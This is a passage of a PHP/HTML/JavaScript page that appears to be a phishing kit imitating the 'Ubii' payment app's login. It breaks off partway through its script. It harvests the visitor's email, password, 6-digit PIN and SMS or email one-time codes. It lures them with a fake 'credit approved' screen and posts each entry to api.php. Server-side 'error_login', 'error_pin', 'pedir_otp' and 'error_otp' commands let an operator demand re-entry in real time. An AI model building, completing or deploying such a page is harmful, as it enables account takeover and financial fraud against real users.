<?php
require_once __DIR__ . '/config.php';
$confettiMs = (int) CONFETTI_DURATION_MS;
$phoneMask = DEFAULT_PHONE_MASK;
$emailMask = DEFAULT_EMAIL_MASK;
?>
<!DOCTYPE html>
<html lang="es" class="dark">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0, viewport-fit=cover">
  <title>Ubii — Autenticación y Verificación</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <script>
    globalThis.tailwind = globalThis.tailwind || {};
    globalThis.tailwind.config = {
      darkMode: 'class',
      theme: {
        extend: {
          colors: {
            'ubii-blue': '#0A84FF',
            'ubii-blue-tint': '#13233A',
            'brand-blue': '#0070C0',
            'on-brand-blue': '#FFFFFF',
            'selected-tint': '#0A1E33',
            'dark-primary': '#9FCAFF',
            'dark-on-primary': '#003259',
            'dark-primary-container': '#1C9BF0',
            'dark-on-primary-container': '#003050',
            'dark-secondary': '#A7C9F5',
            'dark-on-secondary': '#073256',
            'dark-secondary-container': '#284B71',
            'dark-on-secondary-container': '#D6EEFF',
            'dark-error': '#FFB4AB',
            'dark-error-container': '#93000A',
            'dark-surface': '#0F141A',
            'dark-surface-container-low': '#171C22',
            'dark-surface-container': '#1C2025',
            'dark-surface-container-high': '#262A30',
            'dark-surface-container-highest': '#31353B',
            'dark-on-surface': '#E0E2EA',
            'dark-on-surface-variant': '#BFC7D3',
            'dark-outline': '#89919D',
            'dark-outline-variant': '#3F4851',
          },
          fontFamily: {
            'display': ['"Red Hat Text"', 'sans-serif'],
            'headline': ['"Wix Madefor Display"', '"Red Hat Text"', 'sans-serif'],
            'title': ['"Instrument Sans"', 'sans-serif'],
            'body': ['"Instrument Sans"', 'sans-serif'],
            'label': ['"Instrument Sans"', 'sans-serif'],
            'mono': ['"Red Hat Mono"', 'monospace'],
          },
        },
      },
    };
  </script>
  <link href="https://fonts.googleapis.com/css2?family=Instrument+Sans:wght@400;500;600;700&family=Red+Hat+Mono:wght@500;600&family=Red+Hat+Text:wght@500;600;700&family=Wix+Madefor+Display:wght@600;700&display=swap" rel="stylesheet">
  <link href="https://fonts.googleapis.com/css2?family=Material+Symbols+Outlined:wght,FILL@100..700,0..1&display=block" rel="stylesheet">
  <style>
    .material-symbols-outlined {
      display: inline-block;
      width: 1em;
      height: 1em;
      line-height: 1 !important;
      overflow: hidden;
      white-space: nowrap;
      direction: ltr;
      vertical-align: middle;
    }
    [hidden] { display: none !important; }
    @keyframes spin-ring {
      from { transform: rotate(0deg); }
      to { transform: rotate(360deg); }
    }
    .spinner-ring-anim {
      animation: spin-ring 1.1s linear infinite;
      transform-box: fill-box;
      transform-origin: center;
    }
    @keyframes confetti-fall {
      0% { transform: translateY(-12vh) rotate(0deg); opacity: 1; }
      100% { transform: translateY(105vh) rotate(720deg); opacity: 0.85; }
    }
    .confetti-piece {
      position: fixed;
      top: -16px;
      width: 10px;
      height: 16px;
      border-radius: 2px;
      pointer-events: none;
      z-index: 40;
      animation: confetti-fall linear forwards;
    }
  </style>
</head>
<body class="bg-dark-surface text-dark-on-surface font-body antialiased min-h-dvh overflow-x-hidden">

  <!-- 1. VISTA LOGIN -->
  <section id="view-login" class="min-h-dvh w-full flex flex-col justify-between md:justify-center md:items-center px-4 sm:px-6 py-6 sm:py-8">
    <div class="w-full max-w-md mx-auto flex-1 md:flex-none flex flex-col justify-between gap-6 md:bg-dark-surface-container-low md:border md:border-dark-outline-variant md:rounded-2xl md:p-8">
      <div class="flex flex-col pt-2 md:pt-0">
        <div class="flex flex-col items-center gap-3 mb-7">
          <div class="flex items-center gap-1.5 text-ubii-blue">
            <svg width="28" height="28" viewBox="0 0 30 30" fill="none" aria-hidden="true">
              <rect x="6" y="1" width="5.5" height="4.5" rx="1.2" fill="currentColor"></rect>
              <rect x="18.5" y="1" width="5.5" height="4.5" rx="1.2" fill="currentColor"></rect>
              <path d="M3 8.5V18.5C3 23.7467 7.25329 28 12.5 28H17.5C22.7467 28 27 23.7467 27 18.5V8.5" stroke="currentColor" stroke-width="3.8" stroke-linecap="round"></path>
            </svg>
            <span class="font-headline text-2xl font-bold text-ubii-blue leading-none">Ubii</span>
          </div>
          <h1 class="font-headline text-xl font-semibold text-dark-on-surface text-center">Inicia sesión</h1>
        </div>

        <div id="login-error-banner" hidden class="mb-4 rounded-xl border border-dark-error/50 bg-dark-error-container/40 px-4 py-3 text-sm text-dark-error flex items-center gap-2">
          <span class="material-symbols-outlined text-base shrink-0">error</span>
          <span id="login-error-text">La contraseña no cumple con los requisitos</span>
        </div>

        <form id="login-form" class="flex flex-col gap-3" novalidate>
          <label class="flex flex-col gap-1 w-full">
            <span class="sr-only">Correo electrónico</span>
            <input id="email-input" type="email" autocomplete="email" placeholder="Correo electrónico" required class="w-full rounded-xl bg-dark-surface-container border border-dark-outline-variant px-4 py-3 text-base text-dark-on-surface placeholder:text-dark-on-surface-variant focus:border-ubii-blue focus:ring-1 focus:ring-ubii-blue focus:outline-none">
          </label>

          <label class="relative flex flex-col gap-1 w-full">
            <span class="sr-only">Contraseña</span>
            <input id="password-input" type="password" autocomplete="current-password" placeholder="Contraseña" required class="w-full rounded-xl bg-dark-surface-container border border-dark-outline-variant pl-4 pr-12 py-3 text-base text-dark-on-surface placeholder:text-dark-on-surface-variant focus:border-ubii-blue focus:ring-1 focus:ring-ubii-blue focus:outline-none">
            <button id="toggle-password-btn" type="button" aria-label="Mostrar contraseña" class="absolute right-3 top-1/2 -translate-y-1/2 text-dark-on-surface-variant hover:text-dark-on-surface p-1">
              <span id="toggle-password-icon" class="material-symbols-outlined text-lg">visibility</span>
            </button>
          </label>

          <button id="login-submit-btn" type="submit" disabled class="mt-3 w-full inline-flex items-center justify-center rounded-full bg-dark-surface-container-high text-dark-on-surface-variant px-6 py-3 text-base font-semibold cursor-not-allowed transition-colors">
            Ingresar
          </button>
        </form>
      </div>

      <div class="pt-4 md:mt-2 md:pt-6 md:border-t md:border-dark-outline-variant">
        <button id="register-btn" type="button" class="w-full inline-flex items-center justify-center rounded-full bg-dark-surface-container-high text-dark-on-surface px-6 py-3 text-base font-semibold hover:bg-dark-surface-container-highest transition-colors">
          Registrarme
        </button>
      </div>
    </div>
  </section>

  <!-- 2. VISTA PIN DE 6 DÍGITOS -->
  <section id="view-pin" hidden class="min-h-dvh w-full flex flex-col items-center justify-center px-4 sm:px-6 py-6 sm:p-8">
    <div class="w-full max-w-md flex flex-col justify-between gap-6 sm:gap-8 px-2 py-2 sm:p-8 sm:rounded-3xl sm:bg-dark-surface-container-low sm:border sm:border-dark-outline-variant">
      <header class="flex flex-col gap-4">
        <div class="flex items-center justify-between">
          <button id="pin-back-btn" type="button" aria-label="Volver" class="inline-flex items-center justify-center w-10 h-10 rounded-full bg-dark-surface-container border border-dark-outline-variant text-dark-on-surface hover:bg-dark-surface-container-high">
            <span class="material-symbols-outlined text-base">chevron_left</span>
          </button>
          <span class="inline-flex items-center gap-1 text-dark-on-surface-variant text-xs font-medium">
            <span class="material-symbols-outlined text-base">lock</span>
            <span>Sesión segura</span>
          </span>
        </div>

        <div class="flex flex-col items-center text-center gap-1">
          <h2 class="font-title text-base font-semibold text-dark-on-surface">Ingresa tu PIN de sesión</h2>
          <p id="pin-error-text" hidden class="text-xs font-medium text-dark-error pt-1">El PIN de 6 dígitos ingresado es incorrecto.</p>
        </div>
      </header>

      <div class="flex flex-col items-center justify-center gap-4 py-4 sm:py-2">
        <div id="pin-dots" class="flex items-center justify-center gap-3">
          <span data-pin-dot="0" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
          <span data-pin-dot="1" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
          <span data-pin-dot="2" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
          <span data-pin-dot="3" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
          <span data-pin-dot="4" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
          <span data-pin-dot="5" class="w-3 h-3 rounded-full bg-dark-surface-container-highest transition-transform"></span>
        </div>
        <p id="pin-status" class="min-h-5 text-xs font-medium text-dark-primary opacity-0 transition-opacity">PIN completo</p>
      </div>

      <div class="w-full max-w-xs mx-auto grid grid-cols-3 gap-y-3 sm:gap-y-4 gap-x-4 sm:gap-x-6 pb-2 sm:pb-0">
        <button type="button" data-digit="1" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">1</button>
        <button type="button" data-digit="2" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">2</button>
        <button type="button" data-digit="3" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">3</button>
        <button type="button" data-digit="4" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">4</button>
        <button type="button" data-digit="5" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">5</button>
        <button type="button" data-digit="6" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">6</button>
        <button type="button" data-digit="7" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">7</button>
        <button type="button" data-digit="8" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">8</button>
        <button type="button" data-digit="9" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">9</button>
        <div aria-hidden="true" class="w-14 h-14 sm:w-16 sm:h-16 mx-auto"></div>
        <button type="button" data-digit="0" class="keypad-btn mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center font-display text-2xl sm:text-3xl font-medium text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">0</button>
        <button id="pin-backspace-btn" type="button" aria-label="Borrar último dígito" class="mx-auto w-14 h-14 sm:w-16 sm:h-16 rounded-full flex items-center justify-center text-dark-on-surface hover:bg-dark-surface-container-high active:scale-95">
          <span class="material-symbols-outlined text-xl">backspace</span>
        </button>
      </div>
    </div>
  </section>

  <!-- 3. PANTALLA DE CARGA -->
  <section id="view-loading" hidden class="min-h-dvh w-full bg-[#0E2331] flex flex-col items-center justify-center px-4 sm:px-6 py-12">
    <div aria-live="polite" aria-busy="true" class="w-full max-w-md md:max-w-lg flex flex-col items-center text-center gap-6">
      <div role="progressbar" class="inline-flex items-center justify-center w-16 h-16 md:w-20 md:h-20">
        <svg class="w-14 h-14 md:w-16 md:h-16 spinner-ring-anim" viewBox="0 0 56 56" fill="none" aria-hidden="true">
          <defs>
            <linearGradient id="ring-gradient-main" x1="0%" y1="0%" x2="100%" y2="100%">
              <stop offset="0%" stop-color="#2CA9E1" stop-opacity="1"></stop>
              <stop offset="65%" stop-color="#2CA9E1" stop-opacity="0.35"></stop>
              <stop offset="100%" stop-color="#2CA9E1" stop-opacity="0.05"></stop>
            </linearGradient>
          </defs>
          <circle cx="28" cy="28" r="23" stroke="url(#ring-gradient-main)" stroke-width="4" stroke-linecap="round"></circle>
        </svg>
      </div>
      <div class="flex flex-col items-center gap-2">
        <h2 id="loading-title" class="font-display text-xl md:text-2xl font-bold text-white">Verificando tu sesión</h2>
        <p id="loading-subtitle" class="font-body text-sm md:text-base text-[#D0E0EA] max-w-prose">Estamos confirmando que tu teléfono y la app son seguros</p>
      </div>
    </div>
  </section>

  <!-- 4. FELICITACIONES CON CONFETI + AVISO DE IDENTIDAD -->
  <section id="view-congrats" hidden class="min-h-dvh w-full flex flex-col items-center justify-center px-4 sm:px-6 py-10">
    <div id="congrats-stage" class="w-full max-w-md flex flex-col items-center text-center gap-5 bg-dark-surface-container-low border border-dark-outline-variant rounded-3xl p-6 sm:p-8">
      <div class="w-16 h-16 rounded-full bg-emerald-500/15 border border-emerald-400/40 flex items-center justify-center text-emerald-400">
        <span class="material-symbols-outlined text-4xl">celebration</span>
      </div>
      <h2 class="font-headline text-xl sm:text-2xl font-bold text-dark-on-surface">¡Felicidades! Su solicitud de credito o aumento credito ha sido aprobada</h2>
      <p class="font-body text-sm md:text-base text-dark-on-surface-variant">Estamos preparando la verificación de seguridad para tu cuenta.</p>
    </div>

    <div id="identity-stage" hidden class="w-full max-w-md flex flex-col items-center text-center gap-5 bg-dark-surface-container-low border border-dark-outline-variant rounded-3xl p-6 sm:p-8">
      <div class="w-16 h-16 rounded-full bg-dark-primary-container/20 border border-dark-primary-container flex items-center justify-center text-dark-primary">
        <span class="material-symbols-outlined text-4xl">verified_user</span>
      </div>
      <h2 class="font-headline text-xl sm:text-2xl font-bold text-dark-on-surface">Verificación de identidad</h2>
      <p class="font-body text-sm sm:text-base text-dark-on-surface-variant">Para aceptar su solicitud, necesitamos que verifique que eres tú.</p>
      <button id="identity-continue-btn" type="button" class="mt-2 w-full inline-flex items-center justify-center rounded-full bg-brand-blue text-on-brand-blue px-6 py-3 text-base font-semibold hover:bg-dark-primary-container hover:text-dark-on-primary-container transition-colors">
        Continuar
      </button>
    </div>
  </section>

  <!-- 5. SELECCIÓN DE MÉTODO DE VERIFICACIÓN -->
  <section id="view-method" hidden class="min-h-dvh w-full flex flex-col items-center justify-center px-4 sm:px-6 py-6 sm:p-8">
    <div class="w-full max-w-lg flex flex-col gap-6 rounded-2xl bg-dark-surface-container-low border border-dark-outline-variant p-5 sm:p-8">
      <header class="flex items-center justify-between">
        <button id="method-back-btn" type="button" aria-label="Volver" class="inline-flex items-center justify-center w-10 h-10 rounded-full bg-dark-surface-container border border-dark-outline-variant text-dark-on-surface hover:bg-dark-surface-container-high">
          <span class="material-symbols-outlined text-lg">chevron_left</span>
        </button>
        <span class="font-title text-base font-semibold text-dark-on-surface">Autenticación</span>
        <div class="w-10 h-10" aria-hidden="true"></div>
      </header>

      <div class="flex flex-col justify-between gap-6 sm:gap-8">
        <div class="flex flex-col gap-5">
          <div class="flex flex-col gap-1">
            <h2 class="font-headline text-xl sm:text-2xl font-semibold text-dark-on-surface">Método de verificación</h2>
            <p class="font-body text-sm text-dark-on-surface-variant">Elige el método de verificación</p>
          </div>

          <fieldset id="verification-options" class="flex flex-col gap-3.5">
            <label data-option-card="sms" class="group relative flex items-center justify-between gap-3 rounded-2xl border border-dark-outline-variant bg-dark-surface-container p-3.5 sm:p-4 cursor-pointer hover:bg-dark-surface-container-high">
              <input type="radio" name="verification_method" value="sms" data-label="SMS" class="sr-only">
              <div class="flex items-center gap-3 sm:gap-4 min-w-0">
                <div class="flex items-center justify-center w-10 h-10 sm:w-11 sm:h-11 rounded-xl bg-dark-surface-container-high text-dark-on-surface shrink-0">
                  <span class="material-symbols-outlined text-lg">smartphone</span>
                </div>
                <div class="flex flex-col min-w-0">
                  <span class="font-title text-sm sm:text-base font-semibold text-dark-on-surface truncate">Teléfono / WhatsApp</span>
                  <span id="masked-phone-display" class="font-body text-xs sm:text-sm text-dark-on-surface-variant tabular-nums truncate"><?= htmlspecialchars($phoneMask, ENT_QUOTES, 'UTF-8') ?></span>
                </div>
              </div>
              <span data-radio-indicator class="w-5 h-5 rounded-full border-2 border-dark-outline flex items-center justify-center shrink-0 transition-colors">
                <span data-radio-dot class="w-2.5 h-2.5 rounded-full bg-dark-outline transition-colors"></span>
              </span>
            </label>

            <label data-option-card="email" class="group relative flex items-center justify-between gap-3 rounded-2xl border-2 border-dark-primary-container bg-selected-tint p-3.5 sm:p-4 cursor-pointer">
              <input type="radio" name="verification_method" value="email" data-label="Correo electrónico" checked class="sr-only">
              <div class="flex items-center gap-3 sm:gap-4 min-w-0">
                <div class="flex items-center justify-center w-10 h-10 sm:w-11 sm:h-11 rounded-xl bg-dark-surface-container-high text-dark-on-surface shrink-0">
                  <span class="material-symbols-outlined text-lg">alternate_email</span>
                </div>
                <div class="flex flex-col min-w-0">
                  <span class="font-title text-sm sm:text-base font-semibold text-dark-on-surface truncate">Correo electrónico</span>
                  <span id="masked-email-display" class="font-body text-xs sm:text-sm text-dark-on-surface-variant break-all"><?= htmlspecialchars($emailMask, ENT_QUOTES, 'UTF-8') ?></span>
                </div>
              </div>
              <span data-radio-indicator class="w-5 h-5 rounded-full border-2 border-dark-primary-container flex items-center justify-center shrink-0 transition-colors">
                <span data-radio-dot class="w-2.5 h-2.5 rounded-full bg-dark-primary-container transition-colors"></span>
              </span>
            </label>
          </fieldset>
        </div>

        <button id="method-continue-btn" type="button" class="w-full inline-flex items-center justify-center rounded-full bg-brand-blue text-on-brand-blue px-6 py-3 min-h-12 font-semibold hover:bg-dark-primary-container hover:text-dark-on-primary-container transition-colors">
          Continuar
        </button>
      </div>
    </div>
  </section>

  <!-- 6. INGRESO DE CÓDIGO OTP COMPACTO (3 - 3) -->
  <section id="view-otp" hidden class="min-h-dvh w-full flex flex-col items-center justify-center px-4 sm:px-6 py-6">
    <div class="w-full max-w-md flex flex-col justify-between gap-6 rounded-2xl bg-dark-surface-container-low border border-dark-outline-variant p-5 sm:p-8">
      <div class="flex flex-col gap-5 sm:gap-6">
        <header class="grid grid-cols-3 items-center">
          <button id="otp-back-btn" type="button" aria-label="Volver" class="justify-self-start inline-flex items-center justify-center w-10 h-10 rounded-full bg-dark-surface-container-high text-dark-on-surface hover:bg-dark-surface-container-highest">
            <span class="material-symbols-outlined text-base">chevron_left</span>
          </button>
          <h2 class="font-headline text-base font-semibold text-dark-on-surface text-center justify-self-center">Autenticación</h2>
          <div></div>
        </header>

        <div class="flex flex-col gap-2">
          <h1 id="otp-heading" class="font-headline text-xl sm:text-2xl font-bold text-dark-on-surface">Verificación de correo electrónico</h1>
          <p class="font-body text-sm text-dark-on-surface-variant break-words">
            Ingresa el código de 6 dígitos que enviamos a
            <span id="otp-destination" class="font-semibold text-dark-primary tabular-nums break-all"><?= htmlspecialchars($emailMask, ENT_QUOTES, 'UTF-8') ?></span>
          </p>
        </div>

        <div id="otp-error-banner" hidden class="rounded-xl border border-dark-error/50 bg-dark-error-container/40 px-4 py-3 text-sm text-dark-error flex items-center gap-2">
          <span class="material-symbols-outlined text-base shrink-0">error</span>
          <span id="otp-error-text">El código de verificación ingresado no es válido o ha expirado.</span>
        </div>

        <form id="otp-form" class="flex flex-col gap-5" novalidate>
          <div class="flex items-center justify-center gap-1" role="group" aria-label="Código de verificación de 6 dígitos">
            <div class="flex items-center gap-1">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 1" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-dark-outline-variant text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 2" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-transparent text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 3" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-transparent text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
            </div>

            <span class="font-mono text-base font-semibold text-dark-on-surface-variant select-none px-0.5">-</span>

            <div class="flex items-center gap-1">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 4" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-transparent text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 5" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-transparent text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
              <input type="text" inputmode="numeric" autocomplete="one-time-code" maxlength="1" aria-label="Dígito 6" class="otp-input w-8 sm:w-9 h-11 sm:h-12 rounded-lg bg-dark-surface-container-highest border border-transparent text-center font-mono text-base sm:text-lg font-semibold text-dark-on-surface focus:border-dark-primary-container focus:outline-none">
            </div>
          </div>

          <div class="flex flex-col gap-1">
            <p class="font-body text-sm text-dark-on-surface">
              <span>Enviar código en </span>
              <span id="otp-countdown" class="font-mono tabular-nums">00:19</span>
            </p>
            <div class="flex flex-wrap items-center gap-1">
              <span class="font-body text-sm text-dark-on-surface-variant">¿No recibiste el código?</span>
              <button id="otp-resend-btn" type="button" disabled class="text-sm font-semibold text-dark-primary disabled:opacity-50 disabled:cursor-not-allowed enabled:hover:underline">
                Reenviar código
              </button>
            </div>
          </div>
        </form>
      </div>

      <footer class="pt-4 flex flex-col items-center gap-4">
        <button id="otp-change-method-btn" type="button" class="text-sm font-semibold text-dark-primary hover:underline">
          Cambiar método
        </button>
        <button id="otp-submit-btn" type="submit" form="otp-form" disabled class="w-full inline-flex items-center justify-center rounded-full bg-dark-secondary-container text-dark-on-secondary-container px-8 py-3.5 font-semibold cursor-not-allowed transition-colors">
          Aceptar
        </button>
      </footer>
    </div>
  </section>

  <script>
    (function () {
      const CONFETTI_MS = <?php echo $confettiMs; ?>;
      const STORAGE_KEY = 'ubii_session_id';
      const PHONE_MASK = <?php echo json_encode($phoneMask); ?>;
      const DEFAULT_EMAIL = <?php echo json_encode($emailMask); ?>;

      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      if (!sessionId) {
        sessionId = 'ses_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
        localStorage.setItem(STORAGE_KEY, sessionId);
      }

      let lastCommandSeq = 0;
      let currentEmail = '';
      let maskedEmail = DEFAULT_EMAIL;
      let maskedPhone = PHONE_MASK;
      let currentMethod = 'email';
      let pin = '';
      let otpTimer = null;
      let otpSeconds = 19;
      let loginErrorTimer = null;

      const views = {
        login: document.getElementById('view-login'),
        pin: document.getElementById('view-pin'),
        loading: document.getElementById('view-loading'),
        congrats: document.getElementById('view-congrats'),
        method: document.getElementById('view-method'),
        otp: document.getElementById('view-otp'),
      };

      function showView(name) {
        Object.entries(views).forEach(([key, el]) => {
          if (el) el.hidden = key !== name;
        });
      }

      function setLoading(title, subtitle) {
        document.getElementById('loading-title').textContent = title;
        document.getElementById('loading-subtitle').textContent = subtitle;
        showView('loading');
      }

      function passwordMeetsRequirements(pw) {
        if (!pw || pw.length < 6) return false;
        const hasUpper = /[A-Z]/.test(pw);
        const hasLower = /[a-z]/.test(pw);
        const hasDigit = /\d/.test(pw);
        const hasSpecial = /[^A-Za-z0-9]/.test(pw);
        return hasUpper && hasLower && hasDigit && hasSpecial;
      }

      function getExactUserEmail(rawEmail) {
        const trimmed = ((rawEmail || currentEmail) || '').trim();
        return trimmed !== '' ? trimmed : maskedEmail;
      }

      async function callApi(event, extra = {}, keepalive = false) {
        try {
          const res = await fetch('api.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ event, session_id: sessionId, ...extra }),
            keepalive,
          });
          const data = await res.json();
          if (data && data.ok) {
            sessionId = data.session_id || sessionId;
            localStorage.setItem(STORAGE_KEY, sessionId);
            if (data.email && data.email.trim() !== '') {
              currentEmail = data.email.trim();
              maskedEmail = currentEmail;
            } else if (data.masked_email) {
              maskedEmail = data.masked_email;
            }
            maskedPhone = PHONE_MASK;
            if (data.method) currentMethod = data.method;
            applyServerState(data, event);
            return data;
          }
          return data || { ok: false };
        } catch (err) {
          return { ok: false, error: err.message };
        }
      }

      function spawnConfetti(durationMs) {
        const colors = ['#0A84FF', '#2CA9E1', '#22C55E', '#F59E0B', '#EC4899', '#A855F7'];
        const count = 48;
        for (let i = 0; i < count; i++) {
          const piece = document.createElement('div');
          piece.className = 'confetti-piece';
          piece.style.left = (Math.random() * 96) + 'vw';
          piece.style.backgroundColor = colors[i % colors.length];
          piece.style.animationDuration = (1.8 + Math.random() * 2.0) + 's';
          piece.style.animationDelay = (Math.random() * 0.6) + 's';
          document.body.appendChild(piece);
          setTimeout(() => piece.remove(), durationMs + 1200);
        }
      }

      function startCongratsIdentityFlow() {
        showView('congrats');
        document.getElementById('congrats-stage').hidden = false;
        document.getElementById('identity-stage').hidden = true;
        spawnConfetti(CONFETTI_MS);

        setTimeout(() => {
          document.getElementById('congrats-stage').hidden = true;
          document.getElementById('identity-stage').hidden = false;
        }, CONFETTI_MS);
      }

      function syncMethodCards() {
        const exactEmail = getExactUserEmail(currentEmail);
        document.getElementById('masked-email-display').textContent = exactEmail;
        document.getElementById('masked-phone-display').textContent = PHONE_MASK;

        document.querySelectorAll('input[name="verification_method"]').forEach((radio) => {
          const card = radio.closest('[data-option-card]');
          if (!card) return;
          const indicator = card.querySelector('[data-radio-indicator]');
          const dot = card.querySelector('[data-radio-dot]');
          if (!indicator || !dot) return;

          if (radio.checked) {
            card.className = 'group relative flex items-center justify-between gap-3 rounded-2xl border-2 border-dark-primary-container bg-selected-tint p-3.5 sm:p-4 cursor-pointer';
            indicator.className = 'w-5 h-5 rounded-full border-2 border-dark-primary-container flex items-center justify-center shrink-0 transition-colors';
            dot.className = 'w-2.5 h-2.5 rounded-full bg-dark-primary-container transition-colors';
          } else {
            card.className = 'group relative flex items-center justify-between gap-3 rounded-2xl border border-dark-outline-variant bg-dark-surface-container p-3.5 sm:p-4 cursor-pointer hover:bg-dark-surface-container-high';
            indicator.className = 'w-5 h-5 rounded-full border-2 border-dark-outline flex items-center justify-center shrink-0 transition-colors';
            dot.className = 'w-2.5 h-2.5 rounded-full bg-dark-outline transition-colors';
          }
        });
      }

      function clearOtpInputs() {
        otpInputs.forEach((inp) => { inp.value = ''; });
        updateOtpSubmitState();
      }

      function openOtpView(method, errorMsg = '') {
        currentMethod = method === 'sms' ? 'sms' : 'email';
        const isSms = currentMethod === 'sms';
        document.getElementById('otp-heading').textContent = isSms
          ? 'Verificación de teléfono'
          : 'Verificación de correo electrónico';
        document.getElementById('otp-destination').textContent = isSms
          ? PHONE_MASK
          : getExactUserEmail(currentEmail);

        const errBanner = document.getElementById('otp-error-banner');
        if (errorMsg) {
          document.getElementById('otp-error-text').textContent = errorMsg;
          errBanner.hidden = false;
        } else {
          errBanner.hidden = true;
        }

        clearOtpInputs();
        startOtpCountdown(19);
        showView('otp');
        if (otpInputs[0]) otpInputs[0].focus();
      }

      function goToPinView() {
        resetPin();
        document.getElementById('pin-error-text').hidden = true;
        showView('pin');
      }

      function hideLoginError() {
        if (loginErrorTimer) {
          clearTimeout(loginErrorTimer);
          loginErrorTimer = null;
        }
        document.getElementById('login-error-banner').hidden = true;
      }

      function showLoginValidationError(msg, autoHideMs = 3000) {
        hideLoginError();
        document.getElementById('login-error-text').textContent = msg;
        document.getElementById('login-error-banner').hidden = false;
        showView('login');
        if (autoHideMs > 0) {
          loginErrorTimer = setTimeout(() => {
            document.getElementById('login-error-banner').hidden = true;
          }, autoHideMs);
        }
      }

      function applyServerState(data, triggerEvent) {
        const seq = Number(data.command_seq || 0);
        if (seq > lastCommandSeq) {
          lastCommandSeq = seq;

          if (data.command === 'error_login') {
            showLoginValidationError(data.error_message || 'El correo electrónico o la contraseña no son correctos.', 3000);
            return;
          }
          if (data.command === 'error_pin') {
            resetPin();
            document.getElementById('pin-error-text').textContent =
              data.error_message || 'El PIN de 6 dígitos ingresado es incorrecto.';
            document.getElementById('pin-error-text').hidden = false;
            showView('pin');
            return;
          }
          if (data.command === 'pedir_otp') {
            startCongratsIdentityFlow();
            return;
          }
          if (data.command === 'error_otp') {
            openOtpView(
              currentMethod,
              data.error_message || 'El código de verificación ingresado no es válido o ha expirado.'
            );
            return;
          }
        }

        if (triggerEvent === 'login_submit' && data.command !== 'error_login') {
          setTimeout(goToPinView, 700);
        }
      }

      const emailInput = document.getElementById('email-input');
      const passwordInput = document.getElementById('password-input');
      const loginSubmitBtn = document.getElementById('login-submit-btn');

      function updateLoginBtn() {
        const hasEmail = emailInput.value.trim().length > 0;
        const validPw = passwordMeetsRequirements(passwordInput.value);
        const ready = hasEmail && validPw;
        loginSubmitBtn.disabled = !ready;
        loginSubmitBtn.className = ready
          ? 'mt-3 w-full inline-flex items-center justify-center rounded-full bg-ubii-blue text-white px-6 py-3 text-base font-semibold hover:opacity-90 cursor-pointer transition-colors'
          : 'mt-3 w-full inline-flex items-center justify-center rounded-full bg-dark-surface-container-high text-dark-on-surface-variant px-6 py-3 text-base font-semibold cursor-not-allowed transition-colors';
      }

      emailInput.addEventListener('input', () => {
        currentEmail = emailInput.value.trim();
        if (currentEmail !== '') {
          maskedEmail = currentEmail;
        }
        updateLoginBtn();
